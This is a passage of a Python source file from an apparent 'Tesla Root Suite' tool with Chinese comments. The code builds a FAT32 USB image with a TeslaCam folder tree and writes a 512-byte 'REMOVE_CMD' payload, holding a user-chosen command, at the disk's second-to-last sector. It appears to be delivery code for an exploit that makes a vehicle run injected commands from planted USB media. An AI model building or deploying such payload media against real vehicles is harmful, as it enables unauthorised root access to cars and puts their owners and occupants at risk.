        return proc.returncode, (proc.stderr or proc.stdout or "").strip()

    return 1, "写入需要管理员权限：请在终端执行 sudo python3 app.py 重新启动本工具"


# --------------------------------------------------------------------------- #
# 离线镜像生成（纯 Python，稀疏文件）：MBR + FAT32(TeslaCam 目录树) + N-2 载荷
# 不触碰任何物理磁盘；用于无 U 盘时验证载荷落点 / 演示 / 测试。
# --------------------------------------------------------------------------- #
IMAGE_MIN_MB = 36
IMAGE_MAX_MB = 4096
_FAT_RESERVED = 32
_FAT_NFATS = 2
_FAT_PART_START = 2048
_FAT_TAIL = 2048


def fat32_geometry(part_size: int):
    """按分区大小（512 字节扇区数）选簇大小，保证 clusters >= 65525 且 FAT32 合法。

    返回 (fat_sz, data_start, clusters, spc)，单位均为扇区。
    """
    spc = 1
    while spc <= 64:
        fat_sz = 1
        seen: set[int] = set()
        while True:
            data_sectors = part_size - _FAT_RESERVED - _FAT_NFATS * fat_sz
            if data_sectors <= 0:
                break
            clusters = data_sectors // spc
            need = (clusters + 2) * 4
            need = (need + SECTOR_SIZE - 1) // SECTOR_SIZE
            if need == fat_sz:
                break
            if need in seen:
                # 边界值可能在 k 与 k+1 之间震荡，取较大值保证 FAT 表足以容纳全部簇
                fat_sz = max(fat_sz, need)
                break
            seen.add(fat_sz)
            fat_sz = need
        data_start = _FAT_RESERVED + _FAT_NFATS * fat_sz
        clusters = (part_size - data_start) // spc
        if clusters >= 65525:
            return fat_sz, data_start, clusters, spc
        spc *= 2
    raise ValueError(f"分区太小，做不了 FAT32（part={part_size} 扇区），请把 size_mb 调大")


def _fat_boot_sector(part_start: int, part_size: int, fat_sz: int, label: bytes, spc: int) -> bytes:
    import struct
    bs = bytearray(SECTOR_SIZE)
    bs[0:3] = b"\xEB\x58\x90"
    bs[3:11] = b"MSWIN4.1"
    struct.pack_into("<H", bs, 0x0B, SECTOR_SIZE)
    bs[0x0D] = spc
    struct.pack_into("<H", bs, 0x0E, _FAT_RESERVED)
    bs[0x10] = _FAT_NFATS
    struct.pack_into("<H", bs, 0x11, 0)             # root entries (FAT32 为 0)
    struct.pack_into("<H", bs, 0x13, 0)             # total sectors 16
    bs[0x15] = 0xF8                                 # media
    struct.pack_into("<H", bs, 0x16, 0)             # FAT size 16
    struct.pack_into("<H", bs, 0x18, 63)            # sectors per track
    struct.pack_into("<H", bs, 0x1A, 255)           # heads
    struct.pack_into("<I", bs, 0x1C, part_start)    # hidden sectors
    struct.pack_into("<I", bs, 0x20, part_size)     # total sectors 32
    struct.pack_into("<I", bs, 0x24, fat_sz)        # FAT size 32
    struct.pack_into("<H", bs, 0x28, 0)             # ext flags
    struct.pack_into("<H", bs, 0x2A, 0)             # fs version
    struct.pack_into("<I", bs, 0x2C, 2)             # root cluster
    struct.pack_into("<H", bs, 0x30, 1)             # FSInfo sector
    struct.pack_into("<H", bs, 0x32, 6)             # backup boot sector
    bs[0x40] = 0x80                                 # drive number
    bs[0x42] = 0x29                                 # boot signature
    struct.pack_into("<I", bs, 0x43, 0x7E5A2026)    # volume id
    bs[0x47:0x52] = label[:11].ljust(11, b" ")      # volume label
    bs[0x52:0x5A] = b"FAT32   "
    bs[510:512] = b"\x55\xaa"
    return bytes(bs)


def _fat_fsinfo(free_count: int = 0xFFFFFFFF, next_free: int = 0xFFFFFFFF) -> bytes:
    import struct
    s = bytearray(SECTOR_SIZE)
    struct.pack_into("<I", s, 0, 0x41615252)
    struct.pack_into("<I", s, 484, 0x61417272)
    struct.pack_into("<I", s, 488, free_count)
    struct.pack_into("<I", s, 492, next_free)
    struct.pack_into("<H", s, 510, 0xAA55)
    return bytes(s)


def _fat_dirent(name11: bytes, attr: int, cluster: int, size: int = 0) -> bytes:
    import struct
    e = bytearray(32)
    e[0:11] = name11
    e[11] = attr
    date = ((2026 - 1980) << 9) | (1 << 5) | 1       # 2026-01-01
    struct.pack_into("<H", e, 14, 0)
    struct.pack_into("<H", e, 16, date)
    struct.pack_into("<H", e, 18, date)
    struct.pack_into("<H", e, 20, 0)
    struct.pack_into("<H", e, 22, 0)
    struct.pack_into("<H", e, 24, date)
    struct.pack_into("<H", e, 26, cluster & 0xFFFF)
    struct.pack_into("<I", e, 28, size)
    return bytes(e)


def _fat_short_83(longname: str) -> bytes:
    up = longname.upper()
    base, _, ext = up.partition(".")
    bad = ' "*/:<>?\\|+,;=[]'
    base = "".join(c for c in base if c not in bad)
    ext = "".join(c for c in ext if c not in bad)[:3]
    if len(base) <= 8 and len(longname) <= 8:
        return (base.ljust(8) + ext.ljust(3)).encode("ascii")
    return (base[:6].ljust(6) + "~1" + ext.ljust(3)).encode("ascii")


def _fat_lfn_checksum(short11: bytes) -> int:
    s = 0
    for c in short11:
        s = (((s & 1) << 7) + (s >> 1) + c) & 0xFF
    return s


def _fat_lfn_entries(longname: str, short11: bytes) -> bytes:
    import struct
    cs = _fat_lfn_checksum(short11)
    cus = [ord(ch) for ch in longname] + [0x0000]
    while len(cus) % 13 != 0:
        cus.append(0xFFFF)
    n = len(cus) // 13
    offs = [1, 3, 5, 7, 9, 14, 16, 18, 20, 22, 24, 28, 30]
    raw = []
    for i in range(n):
        seq = i + 1
        e = bytearray(32)
        e[0] = seq | (0x40 if seq == n else 0x00)
        e[11] = 0x0F
        e[12] = 0x00
        e[13] = cs
        e[26] = 0x00
        e[27] = 0x00
        for j in range(13):
            struct.pack_into("<H", e, offs[j], cus[i * 13 + j])
        raw.append(bytes(e))
    raw.reverse()
    return b"".join(raw)


def _fat_dir_entry(longname: str, cluster: int) -> bytes:
    short11 = _fat_short_83(longname)
    return _fat_lfn_entries(longname, short11) + _fat_dirent(short11, 0x10, cluster)


def build_mbr_sector(part_start: int, part_size: int) -> bytes:
    """单分区 MBR：一个 FAT32 LBA（0x0C）主分区 + 0x55AA。"""
    import struct
    mbr = bytearray(SECTOR_SIZE)
    e = 446
    mbr[e:e + 4] = b"\x00\xfe\xff\xff"
    mbr[e + 4] = 0x0C
    mbr[e + 5:e + 8] = b"\xfe\xff\xff"
    mbr[e + 8:e + 12] = struct.pack("<I", part_start)
    mbr[e + 12:e + 16] = struct.pack("<I", part_size)
    mbr[510:512] = b"\x55\xaa"
    return bytes(mbr)


def image_plan(size_mb: int) -> dict:
    """校验镜像大小并算出几何：总扇区 N、分区位置、尾部未分配、N-2 载荷偏移。"""
    if not isinstance(size_mb, int) or isinstance(size_mb, bool):
        raise ValueError("size_mb 必须是整数")
    if size_mb < IMAGE_MIN_MB or size_mb > IMAGE_MAX_MB:
        raise ValueError(f"镜像大小需在 {IMAGE_MIN_MB}–{IMAGE_MAX_MB} MB 之间（当前 {size_mb} MB）")
    total = size_mb * 1024 * 1024 // SECTOR_SIZE
    part_start = _FAT_PART_START
    part_size = total - part_start - _FAT_TAIL
    fat_sz, data_start, clusters, spc = fat32_geometry(part_size)
    target = total - 2
    return {
        "size_mb": size_mb,
        "total_sectors": total,
        "part_start": part_start,
        "part_size": part_size,
        "tail_unallocated_sectors": _FAT_TAIL,
        "fat_sz_sectors": fat_sz,
        "data_start_sector": data_start,
        "clusters": clusters,
        "sectors_per_cluster": spc,
        "target_sector": target,
        "target_offset": target * SECTOR_SIZE,
        "last_used_sector": part_start + part_size,
    }


def _write_fat32_partition(fh, part_start: int, part_size: int, label: bytes) -> dict:
    """把 FAT32 分区（BOOT/FSInfo/备份/FAT×2/根目录/TeslaCam 树）按偏移写入稀疏文件。"""
    import struct
    fat_sz, data_start, clusters, spc = fat32_geometry(part_size)

    def wrt(lba_in_part: int, data: bytes):
        fh.seek((part_start + lba_in_part) * SECTOR_SIZE)
        fh.write(data)

    bs = _fat_boot_sector(part_start, part_size, fat_sz, label, spc)
    free = clusters - 5
    wrt(0, bs)
    wrt(1, _fat_fsinfo(free, 7))
    wrt(6, bs)
    wrt(7, _fat_fsinfo(free, 7))

    fat = bytearray(fat_sz * SECTOR_SIZE)
    struct.pack_into("<I", fat, 0, 0x0FFFFFF8)
    struct.pack_into("<I", fat, 4, 0x0FFFFFFF)
    for c in (2, 3, 4, 5, 6):                        # 2=根 3=TeslaCam 4/5/6=三个子目录
        struct.pack_into("<I", fat, c * 4, 0x0FFFFFFF)
    wrt(_FAT_RESERVED, bytes(fat))
    wrt(_FAT_RESERVED + fat_sz, bytes(fat))

    def cluster_lba(c: int) -> int:
        return data_start + (c - 2) * spc

    def write_dir(c: int, entries: bytes):
        wrt(cluster_lba(c), entries.ljust(spc * SECTOR_SIZE, b"\x00"))

    write_dir(2, _fat_dir_entry("TeslaCam", 3))
    tc = (_fat_dirent(b".          ", 0x10, 3)
          + _fat_dirent(b"..         ", 0x10, 0)
          + _fat_dir_entry("RecentClips", 4)
          + _fat_dir_entry("SavedClips", 5)
          + _fat_dir_entry("SentryClips", 6))
    write_dir(3, tc)
    for c in (4, 5, 6):
        write_dir(c, _fat_dirent(b".          ", 0x10, c) + _fat_dirent(b"..         ", 0x10, 3))
    return {"fat_sz": fat_sz, "data_start": data_start, "clusters": clusters, "spc": spc,
            "free_clusters": free}


def build_offline_image(path, size_mb: int = 64, command: str = DEFAULT_COMMAND,
                        label: str = "TESLACAM") -> dict:
    """生成可直接用 dd 写入 U 盘的离线镜像（稀疏文件，未分配块不占空间）。

    布局：LBA0 MBR → LBA 2048.. FAT32 分区（TeslaCam/{RecentClips,SavedClips,SentryClips}）
          → 尾部 2048 扇区未分配 → LBA N-2 为 512 字节 REMOVE_CMD 载荷 → LBA N-1 留空。
    """
    label = str(label or "TESLACAM").strip().upper()
    if not re.fullmatch(r"[A-Z0-9_]{1,11}", label):
        raise ValueError("卷标只能包含 A-Z 0-9 _，最长 11 个字符")
    if not isinstance(size_mb, int) or isinstance(size_mb, bool):
        raise ValueError("size_mb 必须是整数")
    plan = image_plan(size_mb)
    payload, layout = build_payload(command)
    out = Path(path)
    out.parent.mkdir(parents=True, exist_ok=True)
    tmp = out.with_name(out.name + ".tmp")
    try:
        with open(tmp, "wb") as fh:
            fh.truncate(plan["total_sectors"] * SECTOR_SIZE)
            fh.seek(0)
            fh.write(build_mbr_sector(plan["part_start"], plan["part_size"]))
            fat = _write_fat32_partition(fh, plan["part_start"], plan["part_size"], label.encode("ascii"))
            fh.seek(plan["target_offset"])
            fh.write(payload)
            fh.flush()
            os.fsync(fh.fileno())
        os.replace(tmp, out)
    finally:
        try:
            if tmp.exists():
                tmp.unlink()
        except OSError:
            pass
    try:
        os.chmod(out, 0o600)
    except OSError:
        pass
    result = {
        "ok": True,
        "path": str(out),
        "size_bytes": out.stat().st_size,
        "size_human": human_size(out.stat().st_size),
        "size_mb": plan["size_mb"],
        "label": label,
        "command": command,
        "payload_sha256": layout["sha256"],
        "layout": layout,
        "plan": plan,
        "fat32": fat,
    }
    return result


def hexdump(data: bytes, base: int = 0) -> str:
    lines = []
    for i in range(0, len(data), 16):
        row = data[i:i + 16]
        asc = "".join(chr(b) if 32 <= b < 127 else "." for b in row)
        lines.append("%04X  %-47s  %s" % (base + i, " ".join("%02x" % b for b in row), asc))
    return "\n".join(lines)


def _cli(argv=None) -> int:
    import argparse
    ap = argparse.ArgumentParser(description="Tesla Root Suite · U 盘负载与离线镜像工具")
    ap.add_argument("--image", metavar="IMG", help="生成离线镜像到该路径（不会写任何物理盘）")
    ap.add_argument("--size-mb", type=int, default=64, help="镜像大小（MB，36–4096，默认 64）")
    ap.add_argument("--command", default=DEFAULT_COMMAND, help="写入 N-2 的 REMOVE_CMD 命令（≤474 字节可打印 ASCII）")
    ap.add_argument("--label", default="TESLACAM", help="FAT32 卷标（A-Z 0-9 _，≤11 字符）")
    ap.add_argument("--hex", action="store_true", help="只打印 512 字节负载的十六进制与布局")
    ap.add_argument("--json", action="store_true", help="JSON 输出")
    args = ap.parse_args(argv)
    try:
        if args.hex and not args.image:
            payload, layout = build_payload(args.command)
            if args.json:
                print(json.dumps({"ok": True, "layout": layout, "payload_hex": payload.hex()}, ensure_ascii=False))
            else:
                print(hexdump(payload))
                print(json.dumps(layout, ensure_ascii=False))
            return 0
        if not args.image:
            ap.print_help()
            return 2
        res = build_offline_image(args.image, args.size_mb, args.command, args.label)
        if args.json:
            print(json.dumps(res, ensure_ascii=False, indent=2))
        else:
            p = res["plan"]
            print(f"[+] 镜像已生成：{res['path']}（{res['size_human']}，稀疏文件）")
            print(f"    总扇区 N={p['total_sectors']}  N-2={p['target_sector']}  载荷偏移=0x{p['target_offset']:X}")
            print(f"    FAT32 分区 LBA {p['part_start']} + {p['part_size']} 扇区（clusters={p['clusters']}, spc={p['sectors_per_cluster']}）")
            print(f"    尾部未分配 {p['tail_unallocated_sectors']} 扇区；TeslaCam/{{RecentClips,SavedClips,SentryClips}}")
            print(f"    写入命令：{res['command']}  sha256={res['payload_sha256']}")
        return 0
    except Exception as exc:  # noqa: BLE001
        if args.json:
            print(json.dumps({"ok": False, "error": str(exc)}, ensure_ascii=False))
        else:
            print(f"[错误] {exc}", file=sys.stderr)
        return 1


if __name__ == "__main__":
    sys.exit(_cli())
